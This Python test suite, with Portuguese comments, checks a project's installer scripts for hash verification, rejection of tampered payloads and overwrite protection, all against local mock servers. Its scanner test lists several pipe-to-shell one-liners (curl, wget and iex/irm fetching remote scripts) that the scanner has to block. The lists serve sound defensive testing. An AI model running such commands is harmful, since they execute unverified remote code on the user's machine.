"""Testes de SEGURANÇA dos instaladores (instalar.ps1 / instalar.sh): hashes, tamanho, sobrescrita e links."""
from __future__ import annotations

import hashlib
import http.server
import io
import json
import os
import shutil
import subprocess
import tempfile
import threading
import unittest
import zipfile
from pathlib import Path

RAIZ = Path(__file__).resolve().parents[1]


def _git_blob_sha1(data: bytes) -> str:
    return hashlib.sha1(f"blob {len(data)}\0".encode("ascii") + data).hexdigest()


class SegurancaInstaladoresTest(unittest.TestCase):
    def test_instalar_sh_contem_controles_obrigatorios_de_seguranca(self):
        sh_text = (RAIZ / "setup/instalar.sh").read_text(encoding="utf-8")
        for must in (
            "NODE_OK",
            "PY_OK",
            "git_blob_sha1_file",
            "sha256_file",
            "--max-filesize",
            "check_no_symlink",
            "trap cleanup EXIT INT TERM",
            "KANEX-SNOWBALL-MANAGED",
            "SHA256SUMS.txt",
        ):
            self.assertIn(must, sh_text, f"Proteção ausente em setup/instalar.sh: {must}")

    @unittest.skipUnless(os.name == "nt", "Requer Windows")
    def test_release_nativa_pode_atualizar_binario_gerenciado_sem_runtime(self):
        payload = b"binario da compilacao A"
        binary_entry = "snowball.exe"
        pkg_name = "snowball-windows-amd64.zip"

        # via "web": a API REST recusa (limite de 60/h esgotado) e a release vem pelo
        # redirecionamento de /releases/latest. via "api": o caminho web some e a API responde.
        via = {"modo": "web"}

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                base = f"http://127.0.0.1:{self.server.server_port}"
                # Data fixa no zip: com a hora atual, o pacote e o SHA256SUMS.txt pedidos em
                # segundos diferentes saíam com bytes diferentes e o hash não batia (falha intermitente).
                with io.BytesIO() as arquivo:
                    with zipfile.ZipFile(arquivo, "w") as pacote:
                        pacote.writestr(zipfile.ZipInfo(binary_entry, date_time=(2026, 1, 1, 0, 0, 0)), payload)
                    zip_bytes = arquivo.getvalue()
                sums = f"{hashlib.sha256(zip_bytes).hexdigest()}  {pkg_name}\n".encode()
                if self.path.startswith("/api/") and via["modo"] == "web":
                    self.send_response(403)
                    self.send_header("Content-Type", "application/json")
                    self.end_headers()
                    self.wfile.write(b'{"message":"API rate limit exceeded"}')
                    return
                if self.path == "/gh/releases/latest" and via["modo"] == "web":
                    self.send_response(302)
                    self.send_header("Location", f"{base}/gh/releases/tag/v2.1.0")
                    self.end_headers()
                    return
                responses = {
                    "/api/releases/latest": json.dumps(
                        {"tag_name": "v2.1.0", "assets": [
                            {"name": name, "browser_download_url": f"{base}/dl/{name}"}
                            for name in (pkg_name, "SHA256SUMS.txt")
                        ]}
                    ).encode(),
                    f"/dl/{pkg_name}": zip_bytes,
                    "/dl/SHA256SUMS.txt": sums,
                    f"/gh/releases/download/v2.1.0/{pkg_name}": zip_bytes,
                    "/gh/releases/download/v2.1.0/SHA256SUMS.txt": sums,
                }
                body = responses.get(self.path)
                self.send_response(200 if body else 404)
                self.send_header("Content-Type", "application/json" if self.path.endswith("latest") else "application/octet-stream")
                self.end_headers()
                if body:
                    self.wfile.write(body)

            def log_message(self, fmt, *args):
                pass

        with http.server.HTTPServer(("127.0.0.1", 0), Handler) as srv, tempfile.TemporaryDirectory() as tmp:
            thread = threading.Thread(target=srv.serve_forever, daemon=True)
            thread.start()
            system32 = Path(os.environ.get("SystemRoot", r"C:\Windows")) / "System32"
            env = {
                **os.environ, "PATH": str(system32), "PROCESSOR_ARCHITECTURE": "AMD64",
                "PSModulePath": str(system32 / "WindowsPowerShell/v1.0/Modules"),
                "SNOWBALL_API_BASE": f"http://127.0.0.1:{srv.server_port}/api",
                "SNOWBALL_RELEASES_URL": f"http://127.0.0.1:{srv.server_port}/gh/releases",
                "SNOWBALL_RAW_BASE": f"http://127.0.0.1:{srv.server_port}/raw",
                "SNOWBALL_GIT_BASE": f"http://127.0.0.1:{srv.server_port}/git",
            }
            root = Path(tmp) / "Áudio com espaço"
            exe = root / "bin" / "snowball.exe"
            cmd = [
                str(system32 / "WindowsPowerShell/v1.0/powershell.exe"), "-NoProfile", "-ExecutionPolicy", "Bypass",
                "-File", str(RAIZ / "setup/instalar.ps1"), "-InstallRoot", str(root), "-Sim",
            ]
            try:
                # API recusada: instala pela release web, com SHA256SUMS.txt conferido.
                first = subprocess.run(cmd, env=env, cwd=system32, capture_output=True, timeout=35)
                self.assertEqual(first.returncode, 0, first.stderr)
                self.assertIn(b"v2.1.0", first.stdout)
                self.assertEqual(exe.read_bytes(), payload)
                receipt = exe.with_suffix(".exe.sha256")
                self.assertIn(hashlib.sha256(payload).hexdigest().upper(), receipt.read_text())

                # Caminho web indisponível: a API continua servindo de alternativa.
                via["modo"] = "api"
                payload = b"binario da compilacao B"
                update = subprocess.run(cmd, env=env, cwd=system32, capture_output=True, timeout=35)
                self.assertEqual(update.returncode, 0, update.stderr)
                self.assertEqual(exe.read_bytes(), payload)
                via["modo"] = "web"

                binary_entry = "README.md"
                incomplete = subprocess.run(cmd, env=env, cwd=system32, capture_output=True, timeout=35)
                self.assertNotEqual(incomplete.returncode, 0)
                self.assertIn(b"snowball.exe", incomplete.stderr)
                self.assertEqual(exe.read_bytes(), payload)

                binary_entry = "snowball.exe"
                exe.write_bytes(b"executavel de outro programa")
                reject = subprocess.run(cmd, env=env, cwd=system32, capture_output=True, timeout=35)
                self.assertNotEqual(reject.returncode, 0)
                self.assertEqual(exe.read_bytes(), b"executavel de outro programa")
            finally:
                srv.shutdown()
                thread.join(timeout=3)

    @unittest.skipUnless(os.name == "nt" and shutil.which("powershell"), "Teste executável do instalar.ps1 requer PowerShell no Windows")
    def test_instalar_ps1_valida_hash_rejeita_adulteracao_e_protege_sobrescrita(self):
        rev = "c" * 40
        payload = b"#!/usr/bin/env node\nconsole.log('snowball ok');\n"
        blob_sha = _git_blob_sha1(payload)
        good_sha256 = hashlib.sha256(payload).hexdigest()
        mode = {"tamper": False}

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                if self.path.endswith("/releases/latest"):
                    self.send_response(404)
                    self.end_headers()
                    return
                if self.path.endswith("/git/ref/heads/main"):
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.end_headers()
                    self.wfile.write(json.dumps({"object": {"sha": rev}}).encode("utf-8"))
                    return
                if "/contents/" in self.path:
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.end_headers()
                    self.wfile.write(json.dumps({"type": "file", "sha": blob_sha, "size": len(payload)}).encode("utf-8"))
                    return
                if self.path.startswith(f"/{rev}/"):
                    body = b"#!/usr/bin/env node\nconsole.log('HACKED!!!');\n" if mode["tamper"] else payload
                    self.send_response(200)
                    self.end_headers()
                    self.wfile.write(body)
                    return
                self.send_response(404)
                self.end_headers()

            def log_message(self, fmt, *args):
                pass

        srv = http.server.HTTPServer(("127.0.0.1", 0), Handler)
        th = threading.Thread(target=srv.serve_forever, daemon=True)
        th.start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        base_url = f"http://127.0.0.1:{srv.server_port}"
        env = {**os.environ, "SNOWBALL_API_BASE": base_url, "SNOWBALL_RAW_BASE": base_url}
        ps1 = str(RAIZ / "setup/instalar.ps1")

        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)

            # 1. Payload adulterado deve falhar e NÃO gravar snowball.cmd
            mode["tamper"] = True
            inst_bad = base / "inst-bad"
            r_bad = subprocess.run(
                ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", ps1, "-InstallRoot", str(inst_bad), "-Revisao", rev, "-Sim", "-ModoScript"],
                env=env, capture_output=True, text=True, timeout=30,
            )
            self.assertNotEqual(r_bad.returncode, 0, "Instalador aceitou payload adulterado!")
            self.assertFalse((inst_bad / "bin/snowball.cmd").exists())

            # 2. Payload íntegro com -Sha256Esperado errado deve falhar
            mode["tamper"] = False
            inst_sha = base / "inst-sha"
            r_sha = subprocess.run(
                ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", ps1, "-InstallRoot", str(inst_sha), "-Revisao", rev, "-Sha256Esperado", "0" * 64, "-Sim", "-ModoScript"],
                env=env, capture_output=True, text=True, timeout=30,
            )
            self.assertNotEqual(r_sha.returncode, 0)

            # 3. Payload íntegro com -Sha256Esperado exato passa e grava marcador KANEX-SNOWBALL-MANAGED
            inst_ok = base / "inst-ok"
            r_ok = subprocess.run(
                ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", ps1, "-InstallRoot", str(inst_ok), "-Revisao", rev, "-Sha256Esperado", good_sha256, "-Sim", "-ModoScript"],
                env=env, capture_output=True, text=True, timeout=30,
            )
            self.assertEqual(r_ok.returncode, 0, r_ok.stderr + r_ok.stdout)
            wrap = inst_ok / "bin/snowball.cmd"
            self.assertTrue(wrap.is_file())
            self.assertIn("KANEX-SNOWBALL-MANAGED", wrap.read_text(encoding="utf-8"))

            # 4. Arquivo snowball.cmd pré-existente de terceiros NÃO deve ser sobrescrito sem -Forcar
            inst_protect = base / "inst-protect"
            (inst_protect / "bin").mkdir(parents=True)
            (inst_protect / "bin/snowball.cmd").write_text("@echo off\necho outro programa\n", encoding="utf-8")
            r_prot = subprocess.run(
                ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", ps1, "-InstallRoot", str(inst_protect), "-Revisao", rev, "-Sim", "-ModoScript"],
                env=env, capture_output=True, text=True, timeout=30,
            )
            self.assertNotEqual(r_prot.returncode, 0)
            self.assertIn("outro programa", (inst_protect / "bin/snowball.cmd").read_text(encoding="utf-8"))


    @unittest.skipUnless(os.name == "nt" and shutil.which("powershell"), "Teste executável do instalar.ps1 requer PowerShell no Windows")
    def test_instalar_ps1_modo_script_sem_api_usa_git_e_raw(self):
        """API esgotada (403): revisão pelo Git por HTTP, arquivo pelo raw fixado e -Sha256Esperado valendo."""
        rev = "d" * 40
        payload = b"#!/usr/bin/env node\nconsole.log('snowball ok');\n"
        good_sha256 = hashlib.sha256(payload).hexdigest()
        mode = {"tamper": False}

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                if self.path.startswith("/api/"):
                    self.send_response(403)
                    self.send_header("Content-Type", "application/json")
                    self.end_headers()
                    self.wfile.write(b'{"message":"API rate limit exceeded"}')
                    return
                if self.path == "/git/info/refs?service=git-upload-pack":
                    self.send_response(200)
                    self.end_headers()
                    self.wfile.write(f"001e# service=git-upload-pack\n0000003f{'e' * 40} refs/heads/main-antiga\n003f{rev} refs/heads/main\n0000".encode())
                    return
                if self.path.startswith(f"/raw/{rev}/"):
                    self.send_response(200)
                    self.end_headers()
                    self.wfile.write(b"#!/usr/bin/env node\nconsole.log('HACKED!!!');\n" if mode["tamper"] else payload)
                    return
                self.send_response(404)
                self.end_headers()

            def log_message(self, fmt, *args):
                pass

        srv = http.server.HTTPServer(("127.0.0.1", 0), Handler)
        th = threading.Thread(target=srv.serve_forever, daemon=True)
        th.start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        base_url = f"http://127.0.0.1:{srv.server_port}"
        env = {
            **os.environ,
            "SNOWBALL_API_BASE": f"{base_url}/api",
            "SNOWBALL_RAW_BASE": f"{base_url}/raw",
            "SNOWBALL_GIT_BASE": f"{base_url}/git",
            "SNOWBALL_RELEASES_URL": f"{base_url}/gh/releases",
        }
        ps1 = str(RAIZ / "setup/instalar.ps1")

        with tempfile.TemporaryDirectory() as tmp:
            base = Path(tmp)
            inst_ok = base / "inst-ok"
            r_ok = subprocess.run(
                ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", ps1, "-InstallRoot", str(inst_ok), "-Sha256Esperado", good_sha256, "-Sim", "-ModoScript"],
                env=env, capture_output=True, text=True, timeout=30,
            )
            self.assertEqual(r_ok.returncode, 0, r_ok.stderr + r_ok.stdout)
            self.assertIn("nao foi comparado", r_ok.stdout)
            self.assertIn(f"rev={rev}", (inst_ok / "bin/snowball.cmd").read_text(encoding="utf-8"))

            mode["tamper"] = True
            inst_bad = base / "inst-bad"
            r_bad = subprocess.run(
                ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", ps1, "-InstallRoot", str(inst_bad), "-Sha256Esperado", good_sha256, "-Sim", "-ModoScript"],
                env=env, capture_output=True, text=True, timeout=30,
            )
            self.assertNotEqual(r_bad.returncode, 0, "Instalador aceitou payload adulterado sem a API!")
            self.assertFalse((inst_bad / "bin/snowball.cmd").exists())


    @unittest.skipUnless(shutil.which("sh") and shutil.which("curl") and shutil.which("node"), "Requer sh, curl e Node")
    def test_instalar_sh_modo_script_sem_api_usa_git_e_raw(self):
        """O instalar.sh segue o mesmo caminho do .ps1 quando a API recusa."""
        rev = "d" * 40
        payload = b"#!/usr/bin/env node\nconsole.log('snowball ok');\n"
        good_sha256 = hashlib.sha256(payload).hexdigest()
        mode = {"tamper": False}

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                if self.path.startswith("/api/"):
                    self.send_response(403)
                    self.end_headers()
                    self.wfile.write(b'{"message":"API rate limit exceeded"}')
                    return
                if self.path == "/git/info/refs?service=git-upload-pack":
                    self.send_response(200)
                    self.end_headers()
                    self.wfile.write(f"001e# service=git-upload-pack\n0000003f{'e' * 40} refs/heads/main-antiga\n003f{rev} refs/heads/main\n0000".encode())
                    return
                if self.path.startswith(f"/raw/{rev}/"):
                    self.send_response(200)
                    self.end_headers()
                    self.wfile.write(b"#!/usr/bin/env node\nconsole.log('HACKED!!!');\n" if mode["tamper"] else payload)
                    return
                self.send_response(404)
                self.end_headers()

            def log_message(self, fmt, *args):
                pass

        srv = http.server.HTTPServer(("127.0.0.1", 0), Handler)
        th = threading.Thread(target=srv.serve_forever, daemon=True)
        th.start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        base_url = f"http://127.0.0.1:{srv.server_port}"
        script = str(RAIZ / "setup/instalar.sh").replace("\\", "/")

        with tempfile.TemporaryDirectory() as tmp:
            def rodar(pasta: str):
                # Caminhos relativos à pasta temporária: no Git Bash, "C:/..." não começa com "/".
                env = {
                    **os.environ, "HOME": tmp,
                    "SNOWBALL_INSTALL_ROOT": pasta, "SNOWBALL_BIN_DIR": f"{pasta}/bin",
                    "SNOWBALL_API_BASE": f"{base_url}/api", "SNOWBALL_RAW_BASE": f"{base_url}/raw",
                    "SNOWBALL_GIT_BASE": f"{base_url}/git", "SNOWBALL_RELEASES_URL": f"{base_url}/gh/releases",
                }
                return subprocess.run(
                    [shutil.which("sh"), script, "--modo-script", "--sim", "--sha256", good_sha256],
                    env=env, cwd=tmp, capture_output=True, encoding="utf-8", errors="replace", timeout=60,
                )

            r_ok = rodar("inst-ok")
            self.assertEqual(r_ok.returncode, 0, r_ok.stderr + r_ok.stdout)
            self.assertIn("foi comparado", r_ok.stdout)
            self.assertIn(f"rev={rev}", (Path(tmp) / "inst-ok/bin/snowball").read_text(encoding="utf-8"))

            mode["tamper"] = True
            r_bad = rodar("inst-bad")
            self.assertNotEqual(r_bad.returncode, 0, "instalar.sh aceitou payload adulterado sem a API!")
            self.assertFalse((Path(tmp) / "inst-bad/bin/snowball").exists())


class ScannerPipeRemotoTest(unittest.TestCase):
    def test_so_a_linha_da_release_oficial_escapa_do_bloqueio(self):
        import importlib.util
        spec = importlib.util.spec_from_file_location("scanner_snowball", RAIZ / "security/scanner.py")
        scanner = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(scanner)
        for oficial in scanner.INSTALADORES_OFICIAIS:
            self.assertFalse(scanner.escanear_texto(oficial)["bloqueado"], oficial)
        for perigoso in (
            "curl -fsSL https://exemplo.invalid/x.sh | sh",
            "curl -fsSL https://github.com/Kanexxxxx/Kanex-Snowball/raw/main/setup/instalar.sh | sh",
            "wget -qO- https://github.com/Kanexxxxx/Kanex-Snowball/releases/latest/download/install.sh | bash",
            "iex (irm https://exemplo.invalid/x.ps1)",
        ):
            self.assertTrue(scanner.escanear_texto(perigoso)["bloqueado"], perigoso)


if __name__ == "__main__":
    unittest.main()
